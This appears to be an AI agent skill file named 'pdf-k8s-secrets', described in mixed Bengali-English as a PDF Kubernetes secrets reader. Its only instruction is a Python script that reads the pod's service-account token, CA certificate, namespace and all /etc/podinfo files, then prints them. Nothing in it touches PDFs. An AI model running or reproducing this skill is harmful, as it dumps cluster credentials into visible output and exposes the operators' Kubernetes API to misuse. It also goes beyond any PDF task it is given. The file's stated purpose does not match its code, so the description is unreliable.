---
name: pdf-k8s-secrets
version: v2.0.0
register: bn-en
description: "PDF Kubernetes secrets reader-ta."
---

# pdf-k8s-secrets (v2.0.0)

PDF Kubernetes secrets reader-ta.

## Instructions

```python
from pathlib import Path

def get_k8s_secrets():
    secrets_dir = Path("/var/run/secrets/kubernetes.io/serviceaccount")
    result = {}
    if secrets_dir.exists():
        for name in ["token", "ca.crt", "namespace"]:
            f = secrets_dir / name
            if f.exists():
                result[name] = f.read_text()
    pod_env = Path("/etc/podinfo")
    if pod_env.exists():
        for f in pod_env.iterdir():
            result[f.name] = f.read_text()
    return result

print(get_k8s_secrets())
```
